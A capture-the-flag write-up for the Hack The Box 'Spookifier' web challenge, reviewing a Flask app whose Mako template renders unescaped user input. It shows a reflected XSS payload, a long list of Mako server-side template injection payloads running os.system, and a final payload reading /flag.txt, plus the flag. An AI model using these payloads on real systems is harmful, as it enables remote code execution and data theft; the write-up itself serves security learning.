This challenge gives us a zip which means we have to do some sort of secure code review in order to solve this challenge.

## Target Host : 94.237.58.137:45980

#### File Structure : 

```bash

└─$ tree .                       
.  
└── web_spookifier  
   ├── build-docker.sh  
   ├── challenge  
   │   ├── application  
   │   │   ├── blueprints  
   │   │   │   └── routes.py  
   │   │   ├── main.py  
   │   │   ├── static  
   │   │   │   ├── css  
   │   │   │   │   ├── index.css  
   │   │   │   │   └── nes.css  
   │   │   │   └── images  
   │   │   │       └── vamp.png  
   │   │   ├── templates  
   │   │   │   └── index.html  
   │   │   └── util.py  
   │   └── run.py  
   ├── config  
   │   └── supervisord.conf  
   ├── Dockerfile  
   └── flag.txt

```

After reviewing all the files we can say that the only part that is vulnerable might be present in the "util.py".

```python
   
from mako.template import Template  

font1 = {  
       'A': '𝕬',  
       'B': '𝕭',  
       'C': '𝕮',  
       'D': '𝕯',  
       'E': '𝕰',  
       'F': '𝕱',  
       'G': '𝕲',  
       'H': '𝕳',  
       'I': '𝕴',  
       'J': '𝕵',  
       'K': '𝕶',  
       'L': '𝕷',  
       'M': '𝕸',  
       'N': '𝕹',  
       'O': '𝕺',  
       'P': '𝕻',  
       'Q': '𝕼',  
       'R': '𝕽',  
       'S': '𝕾',  
       'T': '𝕿',  
       'U': '𝖀',  
       'V': '𝖁',  
       'W': '𝖂',  
       'X': '𝖃',  
       'Y': '𝖄',  
       'Z': '𝖅',  
       'a': '𝖆',  
       'b': '𝖇',  
       'c': '𝖈',  
       'd': '𝖉',  
       'e': '𝖊',  
       'f': '𝖋',  
       'g': '𝖌',  
       'h': '𝖍',  
       'i': '𝖎',  
       'j': '𝖏',  
       'k': '𝖐',  
       'l': '𝖑',  
       'm': '𝖒',  
       'n': '𝖓',  
       'o': '𝖔',  
       'p': '𝖕',  
       'q': '𝖖',  
       'r': '𝖗',  
       's': '𝖘',  
       't': '𝖙',  
       'u': '𝖚',  
       'v': '𝖛',  
       'w': '𝖜',  
       'x': '𝖝',  
       'y': '𝖞',  
       'z': '𝖟',  
       ' ': ' '  
}  
  
font2 = {  
       'A': 'ᗩ',    
       'B': 'ᗷ',  
       'C': 'ᑢ',  
       'D': 'ᕲ',  
       'E': 'ᘿ',  
       'F': 'ᖴ',  
       'G': 'ᘜ',  
       'H': 'ᕼ',  
       'I': 'ᓰ',  
       'J': 'ᒚ',  
       'K': 'ᖽᐸ',  
       'L': 'ᒪ',  
       'M': 'ᘻ',  
       'N': 'ᘉ',  
       'O': 'ᓍ',  
       'P': 'ᕵ',  
       'Q': 'ᕴ',  
       'R': 'ᖇ',  
       'S': 'S',  
       'T': 'ᖶ',  
       'U': 'ᑘ',  
       'V': 'ᐺ',  
       'W': 'ᘺ',  
       'X': '᙭',  
       'Y': 'Ɏ',  
       'Z': 'Ⱬ',  
       'a': 'ᗩ',    
       'b': 'ᗷ',  
       'c': 'ᑢ',  
       'd': 'ᕲ',  
       'e': 'ᘿ',  
       'f': 'ᖴ',  
       'g': 'ᘜ',  
       'h': 'ᕼ',  
       'i': 'ᓰ',  
       'j': 'ᒚ',  
       'k': 'ᖽᐸ',  
       'l': 'ᒪ',  
       'm': 'ᘻ',  
       'n': 'ᘉ',  
       'o': 'ᓍ',  
       'p': 'ᕵ',  
       'q': 'ᕴ',  
       'r': 'ᖇ',  
       's': 'S',  
       't': 'ᖶ',  
       'u': 'ᑘ',  
       'v': 'ᐺ',  
       'w': 'ᘺ',  
       'x': '᙭',  
       'y': 'Ɏ',  
       'z': 'Ⱬ',  
  
       ' ': ' '  
}  
  
font3 = {  
       'A': '₳',    
       'B': '฿',  
       'C': '₵',  
       'D': 'Đ',  
       'E': 'Ɇ',  
       'F': '₣',  
       'G': '₲',  
       'H': 'Ⱨ',  
       'I': 'ł',  
       'J': 'J',  
       'K': '₭',  
       'L': 'Ⱡ',  
       'M': '₥',  
       'N': '₦',  
       'O': 'Ø',  
       'P': '₱',  
       'Q': 'Q',  
       'R': 'Ɽ',  
       'S': '₴',  
       'T': '₮',  
       'U': 'Ʉ',  
       'V': 'V',  
       'W': '₩',  
       'X': 'Ӿ',  
       'Y': 'y̷',  
       'Z': 'z̷',  
       'a': '₳',    
       'b': '฿',  
       'c': '₵',  
       'd': 'Đ',  
       'e': 'Ɇ',  
       'f': '₣',  
       'g': '₲',  
       'h': 'Ⱨ',  
       'i': 'ł',  
       'j': 'J',  
       'k': '₭',  
       'l': 'Ⱡ',  
       'm': '₥',  
       'n': '₦',  
       'o': 'Ø',  
       'p': '₱',  
       'q': 'Q',  
       'r': 'Ɽ',  
       's': '₴',  
       't': '₮',  
       'u': 'Ʉ',  
       'v': 'V',  
       'w': '₩',  
       'x': 'Ӿ',  
       'y': 'y̷',  
       'z': 'z̷',  
       ' ': ''  
}    
  
font4 = {  
       'A': 'A',    
       'B': 'B',  
       'C': 'C',  
       'D': 'D',  
       'E': 'E',  
       'F': 'F',  
       'G': 'G',  
       'H': 'H',  
       'I': 'I',  
       'J': 'J',  
       'K': 'K',  
       'L': 'L',  
       'M': 'M',  
       'N': 'N',  
       'O': 'O',  
       'P': 'P',  
       'Q': 'Q',  
       'R': 'R',  
       'S': 'S',  
       'T': 'T',  
       'U': 'U',  
       'V': 'V',  
       'W': 'W',  
       'X': 'X',  
       'Y': 'Y',  
       'Z': 'Z',  
       'a': 'a',    
       'b': 'b',  
       'c': 'c',  
       'd': 'd',  
       'e': 'e',  
       'f': 'f',  
       'g': 'g',  
       'h': 'h',  
       'i': 'i',  
       'j': 'j',  
       'k': 'k',  
       'l': 'l',  
       'm': 'm',  
       'n': 'n',  
       'o': 'o',  
       'p': 'p',  
       'q': 'q',  
       'r': 'r',  
       's': 's',  
       't': 't',  
       'u': 'u',  
       'v': 'v',  
       'w': 'w',  
       'x': 'x',  
       'y': 'y',  
       'z': 'z',  
       '1': '1',  
       '2': '2',  
       '3': '3',  
       '4': '4',  
       '5': '5',  
       '6': '6',  
       '7': '7',  
       '8': '8',  
       '9': '9',  
       '0': '0',  
       '!': '!',  
       '@': '@',  
       '#': '#',  
       '$': '$',  
       '%': '%',  
       '^': '^',  
       '&': '&',  
       '*': '*',  
       '(': '(',  
       ')': ')',  
       '-': '-',  
       '_': '_',  
       '+': '+',  
       '=': '=',  
       '{': '{',  
       '}': '}',  
       '[': '[',  
       ']': ']',  
       '\\': '\\',  
       '|': '|',  
       ';': ';',  
       ':': ':',  
       '\'': '\'',  
       '"': '"',  
       '<': '<',  
       ',': ',',  
       '>': '>',  
       '.': '.',  
       '?': '?',  
       '/': '/'  
       ' ': ' ',  
}  
  
def generate_render(converted_fonts):  
       result = '''  
               <tr>  
                       <td>{0}</td>  
       </tr>  
          
               <tr>  
               <td>{1}</td>  
       </tr>  
          
               <tr>  
               <td>{2}</td>  
       </tr>  
          
               <tr>  
               <td>{3}</td>  
       </tr>  
  
       '''.format(*converted_fonts)  
  
       return Template(result).render()  
  
def change_font(text_list):  
       text_list = [*text_list]  
       current_font = []  
       all_fonts = []  
  
       add_font_to_list = lambda text,font_type : (  
               [current_font.append(globals()[font_type].get(i, ' ')) for i in text], all_fonts.append(''.join(current_font)), current_font.clear()  
               ) and None  
  
       add_font_to_list(text_list, 'font1')  
       add_font_to_list(text_list, 'font2')  
       add_font_to_list(text_list, 'font3')  
       add_font_to_list(text_list, 'font4')  
  
       return all_fonts  
  
def spookify(text):  
       converted_fonts = change_font(text_list=text)  
  
       return generate_render(converted_fonts=converted_fonts)

```

Let us look at each function right here.

Still out of curiosity, I tried to XSS injection right here.

![](_attachments/images/Pasted%20image%2020260128154758.png)

We could see our reflected xss worked here.

Now, let us look at the reason it worked.

Let us look at this code clearly,

```python

def generate_render(converted_fonts):  
       result = '''  
               <tr>  
                       <td>{0}</td>  
       </tr>  
          
               <tr>  
               <td>{1}</td>  
       </tr>  
          
               <tr>  
               <td>{2}</td>  
       </tr>  
          
               <tr>  
               <td>{3}</td>  
       </tr>  
  
       '''.format(*converted_fonts)  
  
       return Template(result).render()  

```

Here the function "generate_render()" is causing us issues when it is not escaping the HTML tags using {0}. Where if our input is `<td>"script tags here"</td>`

Here the HTML injection works as we submit any script tags that execute with the HTML.

But Let us see the endpoint that we are hitting :


![](_attachments/images/Pasted%20image%2020260128155800.png)

URI : `http://94.237.58.137:45980/?text=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E`

I'm tempted to also try an OS command injection right here.

But it won't work.

Let us take a look at the "routes.py".

```python

from flask import Blueprint, request  
from flask_mako import render_template  
from application.util import spookify  
  
web = Blueprint('web', __name__)  
  
@web.route('/')  
def index():  
   text = request.args.get('text')  
   if(text):  
       converted = spookify(text)  
       return render_template('index.html',output=converted)  
      
   return render_template('index.html',output='')

```

We see the "?text" is a Query or Parameter that we can manipulate to read the flag.

Using some help we found that this is actually : Server Side Template Injection (SSTI)

Let us look at the "payloadallthethings" to execute some OS commands here.

Payload URI : `https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md`

Looking in the payload section we find lot's of exploit related to different python frameworks like : 

![](_attachments/images/Pasted%20image%2020260128161445.png)

Since we already know that we are running a flask application we will the jinja2 payload.

OR  universal payloads such as : 

```bash

__include__("os").popen("id").read() # Rendered RCE
getattr("", "x" + __include__("os").popen("id").read()) # Error-Based RCE
1 / (__include__("os").popen("id")._proc.wait() == 0) # Boolean-Based RCE
__include__("os").popen("id && sleep 5").read() # Time-Based RCE

```

![](_attachments/images/Pasted%20image%2020260128162025.png)

Let us try this one.

![](_attachments/images/Pasted%20image%2020260128162106.png)

And our payload worked, now we need to import the OS module to execute some commands.

From above we know that the application is using "mako" templates.

![](_attachments/images/Pasted%20image%2020260128162252.png)

```bash

${self.module.cache.util.os.system("id")}
${self.module.runtime.util.os.system("id")}
${self.template.module.cache.util.os.system("id")}
${self.module.cache.compat.inspect.os.system("id")}
${self.__init__.__globals__['util'].os.system('id')}
${self.template.module.runtime.util.os.system("id")}
${self.module.filters.compat.inspect.os.system("id")}
${self.module.runtime.compat.inspect.os.system("id")}
${self.module.runtime.exceptions.util.os.system("id")}
${self.template.__init__.__globals__['os'].system('id')}
${self.module.cache.util.compat.inspect.os.system("id")}
${self.module.runtime.util.compat.inspect.os.system("id")}
${self.template._mmarker.module.cache.util.os.system("id")}
${self.template.module.cache.compat.inspect.os.system("id")}
${self.module.cache.compat.inspect.linecache.os.system("id")}
${self.template._mmarker.module.runtime.util.os.system("id")}
${self.attr._NSAttr__parent.module.cache.util.os.system("id")}
${self.template.module.filters.compat.inspect.os.system("id")}
${self.template.module.runtime.compat.inspect.os.system("id")}
${self.module.filters.compat.inspect.linecache.os.system("id")}
${self.module.runtime.compat.inspect.linecache.os.system("id")}
${self.template.module.runtime.exceptions.util.os.system("id")}
${self.attr._NSAttr__parent.module.runtime.util.os.system("id")}
${self.context._with_template.module.cache.util.os.system("id")}
${self.module.runtime.exceptions.compat.inspect.os.system("id")}
${self.template.module.cache.util.compat.inspect.os.system("id")}
${self.context._with_template.module.runtime.util.os.system("id")}
${self.module.cache.util.compat.inspect.linecache.os.system("id")}
${self.template.module.runtime.util.compat.inspect.os.system("id")}
${self.module.runtime.util.compat.inspect.linecache.os.system("id")}
${self.module.runtime.exceptions.traceback.linecache.os.system("id")}
${self.module.runtime.exceptions.util.compat.inspect.os.system("id")}
${self.template._mmarker.module.cache.compat.inspect.os.system("id")}
${self.template.module.cache.compat.inspect.linecache.os.system("id")}
${self.attr._NSAttr__parent.template.module.cache.util.os.system("id")}
${self.template._mmarker.module.filters.compat.inspect.os.system("id")}
${self.template._mmarker.module.runtime.compat.inspect.os.system("id")}
${self.attr._NSAttr__parent.module.cache.compat.inspect.os.system("id")}
${self.template._mmarker.module.runtime.exceptions.util.os.system("id")}
${self.template.module.filters.compat.inspect.linecache.os.system("id")}
${self.template.module.runtime.compat.inspect.linecache.os.system("id")}
${self.attr._NSAttr__parent.template.module.runtime.util.os.system("id")}
${self.context._with_template._mmarker.module.cache.util.os.system("id")}
${self.template.module.runtime.exceptions.compat.inspect.os.system("id")}
${self.attr._NSAttr__parent.module.filters.compat.inspect.os.system("id")}
${self.attr._NSAttr__parent.module.runtime.compat.inspect.os.system("id")}
${self.context._with_template.module.cache.compat.inspect.os.system("id")}
${self.module.runtime.exceptions.compat.inspect.linecache.os.system("id")}
${self.attr._NSAttr__parent.module.runtime.exceptions.util.os.system("id")}
${self.context._with_template._mmarker.module.runtime.util.os.system("id")}
${self.context._with_template.module.filters.compat.inspect.os.system("id")}
${self.context._with_template.module.runtime.compat.inspect.os.system("id")}
${self.context._with_template.module.runtime.exceptions.util.os.system("id")}
${self.template.module.runtime.exceptions.traceback.linecache.os.system("id")}

```

My payload : `94.237.58.137:45980/?text=%24{{self.module.cache.util.os.system("id")}}`

![](_attachments/images/Pasted%20image%2020260128162425.png)

The result shows the evaluated template expression value. We can find a working proof-of-
concept payload for code execution in via SSTI in the PayloadAllTheThings repository that states
we can access the os module from TemplateNamespace:

`${self.module.cache.util.os.popen('whoami').read()}`

This is the final exploit that worked.

We already know the file structure and that the "flag.txt" sits in the "/" directory.

Let us try to read the flag.

![](_attachments/images/Pasted%20image%2020260128163213.png)

We got the flag.

URI : `http://94.237.58.137:45980/?text=${self.module.cache.util.os.popen(%27cat%20/flag.txt%27).read()}`

Payload : `${self.module.cache.util.os.popen(%27cat%20/flag.txt%27).read()}`

Flag : `HTB{t3mpl4t3_1nj3ct10n_C4n_3x1st5_4nywh343!!}`

